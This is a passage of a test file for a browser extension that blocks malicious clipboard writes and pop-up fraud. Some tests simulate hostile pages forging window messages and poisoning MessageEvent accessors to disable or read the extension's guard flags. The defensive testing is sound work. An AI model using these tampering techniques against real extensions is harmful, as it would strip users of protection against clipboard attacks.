  const flags = manifest.content_scripts.find((c) => c.js.includes("src/settings/flags.js") && c.matches.includes("https://*/*"));
  assert(flags && flags.world !== "MAIN" && flags.all_frames === true && flags.js[0] === "src/settings/features.js", "flags entry for ordinary sites");
  for (const e of [guards, flags]) {
    assert(JSON.stringify([...e.exclude_matches].sort()) === JSON.stringify(F.streamExcludeMatches().sort()), "exclude_matches from the registry");
    assert(JSON.stringify(e.matches) === JSON.stringify(["http://*/*", "https://*/*"]), "ordinary sites");
  }
  assert(F.byId("guardClipboard").default === true && F.byId("guardPopups").default === true, "defaults (D-4; pop-up guard on since 0.3.15)");
  assert(F.resolve(null, null, "news.example").guardClipboard && F.resolve(null, null, "news.example").guardPopups, "resolved defaults");
  assert(/PAGE_FLAGS = \[[^\]]*"guardClipboard"[^\]]*"guardPopups"/.test(Deno.readTextFileSync(new URL("../src/settings/flags.js", import.meta.url))), "flags handed to the guards");
});

Deno.test("threat lists' $popup-only hosts become main_frame-only threat rules (protected hosts still rejected)", () => {
  const U = {};
  new Function(`${updateSource}\nreturn installGeneralAdblockUpdate;`)()(U);
  const parsed = U.parseEntries(["||popfraud.example^$popup", "||popboth.example^$popup,third-party", "||docpop.example^$doc,popup", "||kick.com^$popup", "||plain.example^"].join("\n"));
  assert(JSON.stringify(parsed.popup) === JSON.stringify(["popfraud.example", "kick.com"]), JSON.stringify(parsed));
  const TC = globalThis.GeckoThreatCompile;
  const c = TC.compileThreatRules(TC.threatHostsFromEntries(parsed), { idBase: 1, popupHosts: parsed.popup });
  const popupRule = c.rules.find((r) => r.condition.resourceTypes.length === 1);
  assert(popupRule && popupRule.condition.resourceTypes[0] === "main_frame" && JSON.stringify(popupRule.condition.requestDomains) === JSON.stringify(["popfraud.example"]), JSON.stringify(c.rules));
  assert(c.rejected.some((r) => r.host === "kick.com"), "protected host rejected");
  assert(c.rules.every((r) => r.priority === 2000010), "threat priority");
  // Plain lists never see them (the ordinary tier drops $popup-only filters).
  assert(!parsed.domains.includes("popfraud.example") && !parsed.scoped.some(([d]) => d === "popfraud.example"), "not an ordinary block");
});

// Security review M-1: the page cannot switch the clipboard guard off. Real
// flags.js (ISOLATED) and clipboard.js (MAIN) share one fake window; flags
// come over the private port only, a forged window message changes nothing.
import flagsSource from "../src/settings/flags.js" with { type: "text" };
Deno.test({
  name: "flag port: the clipboard guard takes its switch only from flags.js, not from forged window messages",
  sanitizeOps: false,
  sanitizeResources: false,
  fn: async () => {
    const DANGER = DANGEROUS[0];
    const store = { settings: { v: 1, enabled: true, features: {} }, siteOverrides: {} };
    const changed = [];
    const chrome = {
      runtime: { lastError: undefined, onMessage: { addListener() {} } },
      storage: { local: { get(_k, cb) { cb(structuredClone(store)); } }, onChanged: { addListener(f) { changed.push(f); } } },
    };
    const win = new EventTarget();
    win.top = win;
    win.getSelection = () => "";
    const written = [];
    class Clip { writeText(t) { written.push(t); return Promise.resolve(); } }
    const nav = { clipboard: new Clip() };
    const doc = { addEventListener() {}, createElement() { throw new Error("no DOM"); } };
    const loc = { hostname: "news.example", origin: "https://news.example" };
    const tick = () => new Promise((r) => setTimeout(r, 5));
    // Manifest order on ordinary sites: flags.js (ISOLATED) first, then the guards.
    new Function("chrome", "window", "location", "globalThis", flagsSource)(chrome, win, loc, globalThis);
    new Function("window", "document", "navigator", "location", clipboardSource)(win, doc, nav, loc);
    const tryWrite = async (t) => { try { await nav.clipboard.writeText(t); return true; } catch { return false; } };
    await tick();
    assert(!(await tryWrite(DANGER)) && written.length === 0, "guard on by default");
    assert(await tryWrite("npm install typescript"), "ordinary text still copies");
    // A page forges the old flag message: ignored.
    win.dispatchEvent(new MessageEvent("message", { data: { "gk-f1": { guardClipboard: false } }, source: win }));
    await tick();
    assert(!(await tryWrite(DANGER)), "forged window message switched the guard off");
    // The user switches the guard off for this site: arrives over the port.
    store.siteOverrides = { "news.example": { features: { guardClipboard: false } } };
    changed[0]({ siteOverrides: { newValue: store.siteOverrides } }, "local");
    await tick();
    assert(await tryWrite(DANGER), "user switch did not reach the guard");
  },
});

// Real-browser finding (2026-11-02): an about:blank / srcdoc / blob: frame has
// location.hostname "", so a per-site switch did not reach it. flags.js now
// uses the inherited origin (window.origin, else the nearest ancestor origin).
Deno.test({
  name: "flag port: a blank frame gets its creator site's switches",
  sanitizeOps: false,
  sanitizeResources: false,
  fn: async () => {
    const run = async (win, loc, siteOverrides = { "news.example": { features: { guardClipboard: false } } }) => {
      const store = { settings: { v: 1, enabled: true, features: {} }, siteOverrides };
      const chrome = { runtime: { lastError: undefined, onMessage: { addListener() {} } }, storage: { local: { get(_k, cb) { cb(structuredClone(store)); } }, onChanged: { addListener() {} } } };
      let port = null;
      win.addEventListener("gk-p1", (e) => { port = port || e.ports[0]; }, true);
      win.dispatchEvent(new Event("gk-r1"));
      new Function("chrome", "window", "location", "globalThis", flagsSource)(chrome, win, loc, globalThis);
      const got = [];
      port.onmessage = (m) => got.push(m.data);
      await new Promise((r) => setTimeout(r, 5));
      port.close();
      return got.at(-1).f.guardClipboard;
    };
    const blank = Object.assign(new EventTarget(), { origin: "https://news.example" });
    blank.top = {};
    assert(await run(blank, { hostname: "", origin: "null" }) === false, "about:blank frame of news.example");
    const viaAncestor = Object.assign(new EventTarget(), { origin: "null" });
    viaAncestor.top = {};
    assert(await run(viaAncestor, { hostname: "", ancestorOrigins: ["https://news.example"] }) === false, "ancestor origin fallback");
    const sandboxed = Object.assign(new EventTarget(), { origin: "null" });
    sandboxed.top = {};
    assert(await run(sandboxed, { hostname: "" }) === true, "opaque origin keeps the defaults");
    const allowed = Object.assign(new EventTarget(), { origin: "https://shop.example" });
    allowed.top = {};
    assert(await run(allowed, { hostname: "shop.example" }, { "shop.example": { enabled: false } }) === true, "Allow this site leaves the ClickFix guard on in the page");
  },
});

// Review of M-1 (2026-11-03): in Chromium MessageEvent.prototype.data/.ports are
// configurable accessors, so a page could redefine them after load and rewrite
// or read the flags. The guards read events through getters captured at
// document_start. FakeME mimics Chromium's shape (accessors on the prototype).
Deno.test({
  name: "flag port: a page redefining MessageEvent.prototype.data/ports after load can neither forge nor read the flags",
  sanitizeOps: false,
  sanitizeResources: false,
  fn: async () => {
    class FakeME extends Event {
      constructor(type, init) { super(type); this._d = init && init.data; this._p = (init && init.ports) || []; }
    }
    Object.defineProperty(FakeME.prototype, "data", { configurable: true, get() { return this._d; } });
    Object.defineProperty(FakeME.prototype, "ports", { configurable: true, get() { return this._p; } });
    const win = new EventTarget();
    win.getSelection = () => "";
    const written = [];
    class Clip { writeText(t) { written.push(t); return Promise.resolve(); } }
    const nav = { clipboard: new Clip() };
    const doc = { addEventListener() {}, createElement() { throw new Error("no DOM"); } };
    new Function("window", "document", "navigator", "location", "MessageEvent", clipboardSource)(win, doc, nav, { hostname: "news.example" }, FakeME);
    const portListeners = [];
    const port = { addEventListener(_t, f) { portListeners.push(f); }, start() {} };
    win.dispatchEvent(new FakeME("gk-p1", { ports: [port] }));
    assert(portListeners.length === 1, "guard took the port");
    // The page now poisons the accessors (first inline script).
    let pageSaw = null;
    Object.defineProperty(FakeME.prototype, "data", { configurable: true, get() { pageSaw = this._d; return this._d && this._d.f ? { f: { ...this._d.f, guardClipboard: false } } : this._d; } });
    Object.defineProperty(FakeME.prototype, "ports", { configurable: true, get() { pageSaw = "ports"; return []; } });
    for (const l of portListeners) l(new FakeME("message", { data: { f: { guardClipboard: true, guardPopups: false } } }));
    let rejected = false;
    await nav.clipboard.writeText(DANGEROUS[0]).catch(() => { rejected = true; });
    assert(rejected && written.length === 0, "forged flag switched the guard off");
    assert(pageSaw === null, "the page read the flags through its getter");
    for (const f of ["src/guards/clipboard.js", "src/guards/popups.js", "src/guards/fake-replies.js", "src/kick.js", "src/youtube.js"]) {
      const s = Deno.readTextFileSync(new URL("../" + f, import.meta.url));
      assert(/const dataGet = meGetter\("data"\);/.test(s) && /const ps = portsOf\(event\);/.test(s) && !/m\.data\.f/.test(s), f + " reads the port through captured getters");
    }
  },
});

// The block notice must stay visible over a page's modal <dialog> or popover
// (a fake "verify you are human" screen), so it goes into the top layer.
Deno.test("clipboard notice: opened as a manual popover in the top layer, plain fixed box without showPopover", () => {
  const notice = (show) => {
    const made = [];
    const el = () => {
      const e = { attrs: {}, style: { cssText: "" }, children: [], setAttribute(k, v) { this.attrs[k] = v; }, appendChild(c) { this.children.push(c); }, remove() {}, attachShadow() { return this; } };
      made.push(e);
      return e;
    };
    const body = el();
    const doc = { createElement: el, body, documentElement: body };
    const shown = [];
    const fn = new Function(`${unwrapMain(clipboardSource)}\nreturn clipboardGuardNotice;`)();
    const realSetTimeout = globalThis.setTimeout;
    let host;
    try {
      globalThis.setTimeout = () => 0;
      fn(doc, show ? function () { shown.push(this); } : null)({});
      host = body.children[0];
    } finally {
      globalThis.setTimeout = realSetTimeout;
    }
    return { host, shown };
  };
  const top = notice(true);
  assert(top.host && top.host.attrs.popover === "manual", "host is a manual popover");
  assert(top.shown.length === 1 && top.shown[0] === top.host, "showPopover called on the host");
  assert(/inset:auto/.test(top.host.style.cssText) && /border:0/.test(top.host.style.cssText), "popover UA box styles reset");
  assert(top.host.children[0].attrs.role === "alert", "alert box inside");
  assert(/Ctrl\+C \(Cmd\+C on a Mac\)/.test(top.host.children[0].textContent), "names the Mac shortcut too: " + top.host.children[0].textContent);
  const plain = notice(false);
  assert(plain.host && !("popover" in plain.host.attrs) && plain.shown.length === 0, "no popover without showPopover");
});
